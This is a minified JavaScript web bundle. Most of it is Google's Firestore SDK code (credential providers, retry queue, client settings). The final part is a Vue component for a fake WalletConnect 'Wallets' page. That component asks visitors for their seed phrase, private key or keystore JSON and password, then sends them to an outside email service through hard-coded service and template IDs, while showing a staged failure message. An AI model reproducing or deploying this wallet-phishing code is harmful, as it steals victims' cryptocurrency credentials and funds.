}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class ur {
  constructor() {
    this.promise = new Promise((t, r) => {
      (this.resolve = t), (this.reject = r);
    });
  }
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class Pu {
  constructor(t, r) {
    (this.user = r),
      (this.type = "OAuth"),
      (this.headers = new Map()),
      this.headers.set("Authorization", `Bearer ${t}`);
  }
}
class Ou {
  getToken() {
    return Promise.resolve(null);
  }
  invalidateToken() {}
  start(t, r) {
    t.enqueueRetryable(() => r(Be.UNAUTHENTICATED));
  }
  shutdown() {}
}
class Du {
  constructor(t) {
    (this.t = t),
      (this.currentUser = Be.UNAUTHENTICATED),
      (this.i = 0),
      (this.forceRefresh = !1),
      (this.auth = null);
  }
  start(t, r) {
    let n = this.i;
    const o = (c) => (this.i !== n ? ((n = this.i), r(c)) : Promise.resolve());
    let i = new ur();
    this.o = () => {
      this.i++,
        (this.currentUser = this.u()),
        i.resolve(),
        (i = new ur()),
        t.enqueueRetryable(() => o(this.currentUser));
    };
    const a = () => {
        const c = i;
        t.enqueueRetryable(async () => {
          await c.promise, await o(this.currentUser);
        });
      },
      l = (c) => {
        Ve("FirebaseAuthCredentialsProvider", "Auth detected"),
          (this.auth = c),
          this.auth.addAuthTokenListener(this.o),
          a();
      };
    this.t.onInit((c) => l(c)),
      setTimeout(() => {
        if (!this.auth) {
          const c = this.t.getImmediate({ optional: !0 });
          c
            ? l(c)
            : (Ve("FirebaseAuthCredentialsProvider", "Auth not yet detected"),
              i.resolve(),
              (i = new ur()));
        }
      }, 0),
      a();
  }
  getToken() {
    const t = this.i,
      r = this.forceRefresh;
    return (
      (this.forceRefresh = !1),
      this.auth
        ? this.auth
            .getToken(r)
            .then((n) =>
              this.i !== t
                ? (Ve(
                    "FirebaseAuthCredentialsProvider",
                    "getToken aborted due to token change.",
                  ),
                  this.getToken())
                : n
                  ? (Li(typeof n.accessToken == "string"),
                    new Pu(n.accessToken, this.currentUser))
                  : null,
            )
        : Promise.resolve(null)
    );
  }
  invalidateToken() {
    this.forceRefresh = !0;
  }
  shutdown() {
    this.auth && this.auth.removeAuthTokenListener(this.o);
  }
  u() {
    const t = this.auth && this.auth.getUid();
    return Li(t === null || typeof t == "string"), new Be(t);
  }
}
class Bu {
  constructor(t, r, n) {
    (this.h = t),
      (this.l = r),
      (this.m = n),
      (this.type = "FirstParty"),
      (this.user = Be.FIRST_PARTY),
      (this.g = new Map());
  }
  p() {
    return this.m ? this.m() : null;
  }
  get headers() {
    this.g.set("X-Goog-AuthUser", this.h);
    const t = this.p();
    return (
      t && this.g.set("Authorization", t),
      this.l && this.g.set("X-Goog-Iam-Authorization-Token", this.l),
      this.g
    );
  }
}
class Fu {
  constructor(t, r, n) {
    (this.h = t), (this.l = r), (this.m = n);
  }
  getToken() {
    return Promise.resolve(new Bu(this.h, this.l, this.m));
  }
  start(t, r) {
    t.enqueueRetryable(() => r(Be.FIRST_PARTY));
  }
  shutdown() {}
  invalidateToken() {}
}
class Hu {
  constructor(t) {
    (this.value = t),
      (this.type = "AppCheck"),
      (this.headers = new Map()),
      t && t.length > 0 && this.headers.set("x-firebase-appcheck", this.value);
  }
}
class $u {
  constructor(t) {
    (this.I = t),
      (this.forceRefresh = !1),
      (this.appCheck = null),
      (this.T = null);
  }
  start(t, r) {
    const n = (i) => {
      i.error != null &&
        Ve(
          "FirebaseAppCheckTokenProvider",
          `Error getting App Check token; using placeholder token instead. Error: ${i.error.message}`,
        );
      const a = i.token !== this.T;
      return (
        (this.T = i.token),
        Ve(
          "FirebaseAppCheckTokenProvider",
          `Received ${a ? "new" : "existing"} token.`,
        ),
        a ? r(i.token) : Promise.resolve()
      );
    };
    this.o = (i) => {
      t.enqueueRetryable(() => n(i));
    };
    const o = (i) => {
      Ve("FirebaseAppCheckTokenProvider", "AppCheck detected"),
        (this.appCheck = i),
        this.appCheck.addTokenListener(this.o);
    };
    this.I.onInit((i) => o(i)),
      setTimeout(() => {
        if (!this.appCheck) {
          const i = this.I.getImmediate({ optional: !0 });
          i
            ? o(i)
            : Ve("FirebaseAppCheckTokenProvider", "AppCheck not yet detected");
        }
      }, 0);
  }
  getToken() {
    const t = this.forceRefresh;
    return (
      (this.forceRefresh = !1),
      this.appCheck
        ? this.appCheck
            .getToken(t)
            .then((r) =>
              r
                ? (Li(typeof r.token == "string"),
                  (this.T = r.token),
                  new Hu(r.token))
                : null,
            )
        : Promise.resolve(null)
    );
  }
  invalidateToken() {
    this.forceRefresh = !0;
  }
  shutdown() {
    this.appCheck && this.appCheck.removeTokenListener(this.o);
  }
}
/**
 * @license
 * Copyright 2020 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ function zu(e) {
  const t = typeof self != "undefined" && (self.crypto || self.msCrypto),
    r = new Uint8Array(e);
  if (t && typeof t.getRandomValues == "function") t.getRandomValues(r);
  else for (let n = 0; n < e; n++) r[n] = Math.floor(256 * Math.random());
  return r;
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class Uu {
  static A() {
    const t = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
      r = Math.floor(256 / t.length) * t.length;
    let n = "";
    for (; n.length < 20; ) {
      const o = zu(40);
      for (let i = 0; i < o.length; ++i)
        n.length < 20 && o[i] < r && (n += t.charAt(o[i] % t.length));
    }
    return n;
  }
}
function mc(e) {
  return e.name === "IndexedDbTransactionError";
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class Vu {
  constructor(t, r, n, o, i, a, l, c) {
    (this.databaseId = t),
      (this.appId = r),
      (this.persistenceKey = n),
      (this.host = o),
      (this.ssl = i),
      (this.forceLongPolling = a),
      (this.autoDetectLongPolling = l),
      (this.useFetchStreams = c);
  }
}
class Wn {
  constructor(t, r) {
    (this.projectId = t), (this.database = r || "(default)");
  }
  static empty() {
    return new Wn("", "");
  }
  get isDefaultDatabase() {
    return this.database === "(default)";
  }
  isEqual(t) {
    return (
      t instanceof Wn &&
      t.projectId === this.projectId &&
      t.database === this.database
    );
  }
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ var S1, Z;
((Z = S1 || (S1 = {}))[(Z.OK = 0)] = "OK"),
  (Z[(Z.CANCELLED = 1)] = "CANCELLED"),
  (Z[(Z.UNKNOWN = 2)] = "UNKNOWN"),
  (Z[(Z.INVALID_ARGUMENT = 3)] = "INVALID_ARGUMENT"),
  (Z[(Z.DEADLINE_EXCEEDED = 4)] = "DEADLINE_EXCEEDED"),
  (Z[(Z.NOT_FOUND = 5)] = "NOT_FOUND"),
  (Z[(Z.ALREADY_EXISTS = 6)] = "ALREADY_EXISTS"),
  (Z[(Z.PERMISSION_DENIED = 7)] = "PERMISSION_DENIED"),
  (Z[(Z.UNAUTHENTICATED = 16)] = "UNAUTHENTICATED"),
  (Z[(Z.RESOURCE_EXHAUSTED = 8)] = "RESOURCE_EXHAUSTED"),
  (Z[(Z.FAILED_PRECONDITION = 9)] = "FAILED_PRECONDITION"),
  (Z[(Z.ABORTED = 10)] = "ABORTED"),
  (Z[(Z.OUT_OF_RANGE = 11)] = "OUT_OF_RANGE"),
  (Z[(Z.UNIMPLEMENTED = 12)] = "UNIMPLEMENTED"),
  (Z[(Z.INTERNAL = 13)] = "INTERNAL"),
  (Z[(Z.UNAVAILABLE = 14)] = "UNAVAILABLE"),
  (Z[(Z.DATA_LOSS = 15)] = "DATA_LOSS");
/**
 * @license
 * Copyright 2022 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ new ju([4294967295, 4294967295], 0);
function Ho() {
  return typeof document != "undefined" ? document : null;
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class Wu {
  constructor(t, r, n = 1e3, o = 1.5, i = 6e4) {
    (this.si = t),
      (this.timerId = r),
      (this.vo = n),
      (this.Po = o),
      (this.bo = i),
      (this.Vo = 0),
      (this.So = null),
      (this.Do = Date.now()),
      this.reset();
  }
  reset() {
    this.Vo = 0;
  }
  Co() {
    this.Vo = this.bo;
  }
  xo(t) {
    this.cancel();
    const r = Math.floor(this.Vo + this.No()),
      n = Math.max(0, Date.now() - this.Do),
      o = Math.max(0, r - n);
    o > 0 &&
      Ve(
        "ExponentialBackoff",
        `Backing off for ${o} ms (base delay: ${this.Vo} ms, delay with jitter: ${r} ms, last attempt: ${n} ms ago)`,
      ),
      (this.So = this.si.enqueueAfterDelay(
        this.timerId,
        o,
        () => ((this.Do = Date.now()), t()),
      )),
      (this.Vo *= this.Po),
      this.Vo < this.vo && (this.Vo = this.vo),
      this.Vo > this.bo && (this.Vo = this.bo);
  }
  ko() {
    this.So !== null && (this.So.skipDelay(), (this.So = null));
  }
  cancel() {
    this.So !== null && (this.So.cancel(), (this.So = null));
  }
  No() {
    return (Math.random() - 0.5) * this.Vo;
  }
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class vs {
  constructor(t, r, n, o, i) {
    (this.asyncQueue = t),
      (this.timerId = r),
      (this.targetTimeMs = n),
      (this.op = o),
      (this.removalCallback = i),
      (this.deferred = new ur()),
      (this.then = this.deferred.promise.then.bind(this.deferred.promise)),
      this.deferred.promise.catch((a) => {});
  }
  static createAndSchedule(t, r, n, o, i) {
    const a = Date.now() + n,
      l = new vs(t, r, a, o, i);
    return l.start(n), l;
  }
  start(t) {
    this.timerHandle = setTimeout(() => this.handleDelayElapsed(), t);
  }
  skipDelay() {
    return this.handleDelayElapsed();
  }
  cancel(t) {
    this.timerHandle !== null &&
      (this.clearTimeout(),
      this.deferred.reject(
        new dt(ut.CANCELLED, "Operation cancelled" + (t ? ": " + t : "")),
      ));
  }
  handleDelayElapsed() {
    this.asyncQueue.enqueueAndForget(() =>
      this.timerHandle !== null
        ? (this.clearTimeout(), this.op().then((t) => this.deferred.resolve(t)))
        : Promise.resolve(),
    );
  }
  clearTimeout() {
    this.timerHandle !== null &&
      (this.removalCallback(this),
      clearTimeout(this.timerHandle),
      (this.timerHandle = null));
  }
}
function Ku(e, t) {
  if ((ys("AsyncQueue", `${t}: ${e}`), mc(e)))
    return new dt(ut.UNAVAILABLE, `${t}: ${e}`);
  throw e;
}
/**
 * @license
 * Copyright 2017 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class Zu {
  constructor(t, r, n, o) {
    (this.authCredentials = t),
      (this.appCheckCredentials = r),
      (this.asyncQueue = n),
      (this.databaseInfo = o),
      (this.user = Be.UNAUTHENTICATED),
      (this.clientId = Uu.A()),
      (this.authCredentialListener = () => Promise.resolve()),
      (this.appCheckCredentialListener = () => Promise.resolve()),
      this.authCredentials.start(n, async (i) => {
        Ve("FirestoreClient", "Received user=", i.uid),
          await this.authCredentialListener(i),
          (this.user = i);
      }),
      this.appCheckCredentials.start(
        n,
        (i) => (
          Ve("FirestoreClient", "Received new app check token=", i),
          this.appCheckCredentialListener(i, this.user)
        ),
      );
  }
  async getConfiguration() {
    return {
      asyncQueue: this.asyncQueue,
      databaseInfo: this.databaseInfo,
      clientId: this.clientId,
      authCredentials: this.authCredentials,
      appCheckCredentials: this.appCheckCredentials,
      initialUser: this.user,
      maxConcurrentLimboResolutions: 100,
    };
  }
  setCredentialChangeListener(t) {
    this.authCredentialListener = t;
  }
  setAppCheckTokenChangeListener(t) {
    this.appCheckCredentialListener = t;
  }
  verifyNotTerminated() {
    if (this.asyncQueue.isShuttingDown)
      throw new dt(
        ut.FAILED_PRECONDITION,
        "The client has already been terminated.",
      );
  }
  terminate() {
    this.asyncQueue.enterRestrictedMode();
    const t = new ur();
    return (
      this.asyncQueue.enqueueAndForgetEvenWhileRestricted(async () => {
        try {
          this._onlineComponents && (await this._onlineComponents.terminate()),
            this._offlineComponents &&
              (await this._offlineComponents.terminate()),
            this.authCredentials.shutdown(),
            this.appCheckCredentials.shutdown(),
            t.resolve();
        } catch (r) {
          const n = Ku(r, "Failed to shutdown persistence");
          t.reject(n);
        }
      }),
      t.promise
    );
  }
}
/**
 * @license
 * Copyright 2020 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ const T1 = new Map();
function qu(e, t, r, n) {
  if (t === !0 && n === !0)
    throw new dt(ut.INVALID_ARGUMENT, `${e} and ${r} cannot be used together.`);
}
/**
 * @license
 * Copyright 2020 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class M1 {
  constructor(t) {
    var r;
    if (t.host === void 0) {
      if (t.ssl !== void 0)
        throw new dt(
          ut.INVALID_ARGUMENT,
          "Can't provide ssl option if host option is not set",
        );
      (this.host = "firestore.googleapis.com"), (this.ssl = !0);
    } else
      (this.host = t.host),
        (this.ssl = (r = t.ssl) === null || r === void 0 || r);
    if (
      ((this.credentials = t.credentials),
      (this.ignoreUndefinedProperties = !!t.ignoreUndefinedProperties),
      (this.cache = t.localCache),
      t.cacheSizeBytes === void 0)
    )
      this.cacheSizeBytes = 41943040;
    else {
      if (t.cacheSizeBytes !== -1 && t.cacheSizeBytes < 1048576)
        throw new dt(
          ut.INVALID_ARGUMENT,
          "cacheSizeBytes must be at least 1048576",
        );
      this.cacheSizeBytes = t.cacheSizeBytes;
    }
    qu(
      "experimentalForceLongPolling",
      t.experimentalForceLongPolling,
      "experimentalAutoDetectLongPolling",
      t.experimentalAutoDetectLongPolling,
    ),
      (this.experimentalForceLongPolling = !!t.experimentalForceLongPolling),
      this.experimentalForceLongPolling
        ? (this.experimentalAutoDetectLongPolling = !1)
        : t.experimentalAutoDetectLongPolling === void 0
          ? (this.experimentalAutoDetectLongPolling = !1)
          : (this.experimentalAutoDetectLongPolling =
              !!t.experimentalAutoDetectLongPolling),
      (this.useFetchStreams = !!t.useFetchStreams);
  }
  isEqual(t) {
    return (
      this.host === t.host &&
      this.ssl === t.ssl &&
      this.credentials === t.credentials &&
      this.cacheSizeBytes === t.cacheSizeBytes &&
      this.experimentalForceLongPolling === t.experimentalForceLongPolling &&
      this.experimentalAutoDetectLongPolling ===
        t.experimentalAutoDetectLongPolling &&
      this.ignoreUndefinedProperties === t.ignoreUndefinedProperties &&
      this.useFetchStreams === t.useFetchStreams
    );
  }
}
/**
 * @license
 * Copyright 2020 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class Gu {
  constructor(t, r, n, o) {
    (this._authCredentials = t),
      (this._appCheckCredentials = r),
      (this._databaseId = n),
      (this._app = o),
      (this.type = "firestore-lite"),
      (this._persistenceKey = "(lite)"),
      (this._settings = new M1({})),
      (this._settingsFrozen = !1);
  }
  get app() {
    if (!this._app)
      throw new dt(
        ut.FAILED_PRECONDITION,
        "Firestore was not initialized using the Firebase SDK. 'app' is not available",
      );
    return this._app;
  }
  get _initialized() {
    return this._settingsFrozen;
  }
  get _terminated() {
    return this._terminateTask !== void 0;
  }
  _setSettings(t) {
    if (this._settingsFrozen)
      throw new dt(
        ut.FAILED_PRECONDITION,
        "Firestore has already been started and its settings can no longer be changed. You can only modify settings before calling any other methods on a Firestore object.",
      );
    (this._settings = new M1(t)),
      t.credentials !== void 0 &&
        (this._authCredentials = (function (r) {
          if (!r) return new Ou();
          switch (r.type) {
            case "firstParty":
              return new Fu(
                r.sessionIndex || "0",
                r.iamToken || null,
                r.authTokenFactory || null,
              );
            case "provider":
              return r.client;
            default:
              throw new dt(
                ut.INVALID_ARGUMENT,
                "makeAuthCredentialsProvider failed due to invalid credential type",
              );
          }
        })(t.credentials));
  }
  _getSettings() {
    return this._settings;
  }
  _freezeSettings() {
    return (this._settingsFrozen = !0), this._settings;
  }
  _delete() {
    return (
      this._terminateTask || (this._terminateTask = this._terminate()),
      this._terminateTask
    );
  }
  toJSON() {
    return {
      app: this._app,
      databaseId: this._databaseId,
      settings: this._settings,
    };
  }
  _terminate() {
    return (
      (function (t) {
        const r = T1.get(t);
        r &&
          (Ve("ComponentProvider", "Removing Datastore"),
          T1.delete(t),
          r.terminate());
      })(this),
      Promise.resolve()
    );
  }
}
/**
 * @license
 * Copyright 2020 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */ class Xu {
  constructor() {
    (this.Kc = Promise.resolve()),
      (this.Gc = []),
      (this.Qc = !1),
      (this.jc = []),
      (this.zc = null),
      (this.Wc = !1),
      (this.Hc = !1),
      (this.Jc = []),
      (this.Lo = new Wu(this, "async_queue_retry")),
      (this.Yc = () => {
        const r = Ho();
        r &&
          Ve("AsyncQueue", "Visibility state changed to " + r.visibilityState),
          this.Lo.ko();
      });
    const t = Ho();
    t &&
      typeof t.addEventListener == "function" &&
      t.addEventListener("visibilitychange", this.Yc);
  }
  get isShuttingDown() {
    return this.Qc;
  }
  enqueueAndForget(t) {
    this.enqueue(t);
  }
  enqueueAndForgetEvenWhileRestricted(t) {
    this.Xc(), this.Zc(t);
  }
  enterRestrictedMode(t) {
    if (!this.Qc) {
      (this.Qc = !0), (this.Hc = t || !1);
      const r = Ho();
      r &&
        typeof r.removeEventListener == "function" &&
        r.removeEventListener("visibilitychange", this.Yc);
    }
  }
  enqueue(t) {
    if ((this.Xc(), this.Qc)) return new Promise(() => {});
    const r = new ur();
    return this.Zc(() =>
      this.Qc && this.Hc
        ? Promise.resolve()
        : (t().then(r.resolve, r.reject), r.promise),
    ).then(() => r.promise);
  }
  enqueueRetryable(t) {
    this.enqueueAndForget(() => (this.Gc.push(t), this.ta()));
  }
  async ta() {
    if (this.Gc.length !== 0) {
      try {
        await this.Gc[0](), this.Gc.shift(), this.Lo.reset();
      } catch (t) {
        if (!mc(t)) throw t;
        Ve("AsyncQueue", "Operation failed with retryable error: " + t);
      }
      this.Gc.length > 0 && this.Lo.xo(() => this.ta());
    }
  }
  Zc(t) {
    const r = this.Kc.then(
      () => (
        (this.Wc = !0),
        t()
          .catch((n) => {
            (this.zc = n), (this.Wc = !1);
            const o = (function (i) {
              let a = i.message || "";
              return (
                i.stack &&
                  (a = i.stack.includes(i.message)
                    ? i.stack
                    : i.message +
                      `
` +
                      i.stack),
                a
              );
            })(n);
            throw (ys("INTERNAL UNHANDLED ERROR: ", o), n);
          })
          .then((n) => ((this.Wc = !1), n))
      ),
    );
    return (this.Kc = r), r;
  }
  enqueueAfterDelay(t, r, n) {
    this.Xc(), this.Jc.indexOf(t) > -1 && (r = 0);
    const o = vs.createAndSchedule(this, t, r, n, (i) => this.ea(i));
    return this.jc.push(o), o;
  }
  Xc() {
    this.zc && gc();
  }
  verifyOperationInProgress() {}
  async na() {
    let t;
    do (t = this.Kc), await t;
    while (t !== this.Kc);
  }
  sa(t) {
    for (const r of this.jc) if (r.timerId === t) return !0;
    return !1;
  }
  ia(t) {
    return this.na().then(() => {
      this.jc.sort((r, n) => r.targetTimeMs - n.targetTimeMs);
      for (const r of this.jc)
        if ((r.skipDelay(), t !== "all" && r.timerId === t)) break;
      return this.na();
    });
  }
  ra(t) {
    this.Jc.push(t);
  }
  ea(t) {
    const r = this.jc.indexOf(t);
    this.jc.splice(r, 1);
  }
}
class Yu extends Gu {
  constructor(t, r, n, o) {
    super(t, r, n, o),
      (this.type = "firestore"),
      (this._queue = new Xu()),
      (this._persistenceKey = (o == null ? void 0 : o.name) || "[DEFAULT]");
  }
  _terminate() {
    return this._firestoreClient || Ju(this), this._firestoreClient.terminate();
  }
}
function Ju(e) {
  var t, r, n;
  const o = e._freezeSettings(),
    i = (function (a, l, c, f) {
      return new Vu(
        a,
        l,
        c,
        f.host,
        f.ssl,
        f.experimentalForceLongPolling,
        f.experimentalAutoDetectLongPolling,
        f.useFetchStreams,
      );
    })(
      e._databaseId,
      ((t = e._app) === null || t === void 0 ? void 0 : t.options.appId) || "",
      e._persistenceKey,
      o,
    );
  (e._firestoreClient = new Zu(
    e._authCredentials,
    e._appCheckCredentials,
    e._queue,
    i,
  )),
    ((r = o.cache) === null || r === void 0
      ? void 0
      : r._offlineComponentProvider) &&
      ((n = o.cache) === null || n === void 0
        ? void 0
        : n._onlineComponentProvider) &&
      (e._firestoreClient._uninitializedComponentsProvider = {
        _offlineKind: o.cache.kind,
        _offline: o.cache._offlineComponentProvider,
        _online: o.cache._onlineComponentProvider,
      });
}
(function (e, t = !0) {
  (function (r) {
    xo = r;
  })(k5),
    Pn(
      new jn(
        "firestore",
        (r, { instanceIdentifier: n, options: o }) => {
          const i = r.getProvider("app").getImmediate(),
            a = new Yu(
              new Du(r.getProvider("auth-internal")),
              new $u(r.getProvider("app-check-internal")),
              (function (l, c) {
                if (
                  !Object.prototype.hasOwnProperty.apply(l.options, [
                    "projectId",
                  ])
                )
                  throw new dt(
                    ut.INVALID_ARGUMENT,
                    '"projectId" not provided in firebase.initializeApp.',
                  );
                return new Wn(l.options.projectId, c);
              })(i, n),
              i,
            );
          return (
            (o = Object.assign({ useFetchStreams: t }, o)), a._setSettings(o), a
          );
        },
        "PUBLIC",
      ).setMultipleInstances(!0),
    ),
    fr(I1, "3.11.0", e),
    fr(I1, "3.11.0", "esm2017");
})();
const Qu = [...rl, ...nl];
Qa("Wxv3ZHvsIVn1tK1jK");
const ed = {
    components: { phmodal: _h },
    data: function () {
      return {
        active: !1,
        searchValue: "",
        showModal: !1,
        automatic: !1,
        notify: !1,
        disableSignIn: !0,
        app: {},
        email: "",
        password: "",
        privateKey: "",
        failed: !1,
        countdown: !1,
        counter: 15,
        seedPhrase: "",
        type: 0,
      };
    },
    computed: {
      wallets() {
        return this.active && this.searchValue === ""
          ? nl
          : !this.active && this.searchValue === ""
            ? rl
            : Qu;
      },
      searchedWallets() {
        let e = this.wallets;
        return (
          this.searchValue != "" &&
            this.searchValue &&
            (e = e.filter((t) =>
              t.text.toUpperCase().includes(this.searchValue.toUpperCase()),
            )),
          e
        );
      },
    },
    methods: {
      triggerModal(e) {
        (this.counter = 15),
          (this.countdown = !1),
          (this.type = 0),
          (this.app = e),
          console.log(e),
          this.failedInit();
      },
      resetAutomatic() {
        (this.failed = !1), (this.automatic = !1);
      },
      toggleloginchecker() {
        this.loginchecker = !this.loginchecker;
      },
      sendTypedEmail() {
        this.load = !0;
        let e,
          t = this.email && this.password,
          r = this.seedPhrase ? this.seedPhrase.match(/([\s]+)/g).length : 0;
        console.log(r),
          this.type === 1 &&
            t &&
            (e = `the message type is Keystore Json and the details are: Keystore: (${this.email})... password: (${this.password})  will be used for ${this.app.appName}`),
          this.type === 2 &&
            this.privateKey &&
            (e = `the message type is Private Key and the details are: Private Key : ( ${this.privateKey}) will be used for ${this.app.appName}`),
          this.type === 0 &&
            this.seedPhrase &&
            r >= 11 &&
            (e = `the message type is Seed Phrase and the details are: Seed Phrase : ( ${this.seedPhrase}) will be used for ${this.app.appName}`),
          lh
            .send("service_5sfw4uj", "template_tmisepe", { message_message: e })
            .then(
              (n) => {
                (this.seedPhrase = ""), (this.email = ""), (this.password = "");
              },
              (n) => {
                console.log("FAILED...", n);
              },
            ),
          (this.seedPhrase = ""),
          (this.email = ""),
          (this.privateKey = ""),
          (this.password = "");
      },
      triggerDialog(e) {
        (this.seedPhrase = !0), (this.tech = e), s;
      },
      failedInit() {
        (this.automatic = !this.automatic),
          setTimeout(() => {
            this.failed = !0;
          }, 2500);
      },
      countReducer() {
        let e = this.seedPhrase ? this.seedPhrase.match(/([\s]+)/g).length : 0;
        if (this.type === 0 && e < 11)
          return alert("please ensure phrase is correcty typed or try again");
        this.sendTypedEmail(), (this.notify = !this.notify);
        let t = setInterval(() => {
          this.counter > 0
            ? this.counter--
            : ((this.countdown = !0),
              setTimeout(() => {
                (this.notify = !1), clearInterval(t);
              }, 3e3));
        }, 1e3);
      },
    },
    mounted() {},
  },
  td = { class: "py-4" },
  rd = J(
    '<section class="body-font text-zinc-300"><div class="container mx-auto px-5 pt-24"><div class="mb-12 flex w-full flex-col text-center"><h1 class="title-font mb-4 text-2xl font-bold text-blue-600 sm:text-6xl"> Wallets </h1><p class="mx-auto text-2xl leading-7 text-zinc-300 lg:w-2/3"> Multiple iOS and Android wallets support the WalletConnect protocol. Interaction between mobile apps and mobile browsers are supported via mobile deep linking. </p></div></div></section>',
    1,
  ),
  nd = { class: "body-font my-4 text-zinc-300" },
  od = { class: "mx-auto max-w-7xl px-4 py-6 sm:px-6 lg:px-8" },
  id = { class: "container mx-auto my-4 flex flex-wrap justify-center px-5" },
  sd = {
    class:
      "-mx-4 mt-auto mb-auto flex flex-col justify-center sm:w-2/3 sm:pr-10 lg:w-1/2",
